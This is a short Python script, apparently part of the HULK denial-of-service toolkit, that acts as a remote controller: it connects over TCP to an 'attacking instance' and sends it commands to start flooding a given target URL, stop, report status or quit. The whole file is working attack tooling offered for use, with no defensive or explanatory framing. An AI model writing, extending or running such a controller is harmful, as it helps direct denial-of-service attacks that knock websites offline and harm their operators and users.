#!/usr/bin/env python3
"""HULK v4 remote controller - send START/STOP/STATUS/QUIT to an attacking instance.

Usage:
  python3 hulk_ctl.py --host 1.2.3.4 --port 7777 stop
  python3 hulk_ctl.py --host 1.2.3.4 --port 7777 status
  python3 hulk_ctl.py --host 1.2.3.4 --port 7777 start https://target.com/
"""
import argparse
import socket
import sys


def main():
    p = argparse.ArgumentParser(description="HULK v4 remote controller")
    p.add_argument("--host", required=True)
    p.add_argument("--port", type=int, default=7777)
    p.add_argument("command", choices=["start", "stop", "status", "quit"])
    p.add_argument("url", nargs="?", default="", help="Target for START")
    args = p.parse_args()
    msg = args.command.upper()
    if args.url:
        msg += " " + args.url
    s = socket.create_connection((args.host, args.port), timeout=10)
    s.sendall((msg + "\n").encode())
    data = s.recv(4096).decode()
    print(data.strip())
    s.close()
    sys.exit(0)


if __name__ == "__main__":
    main()
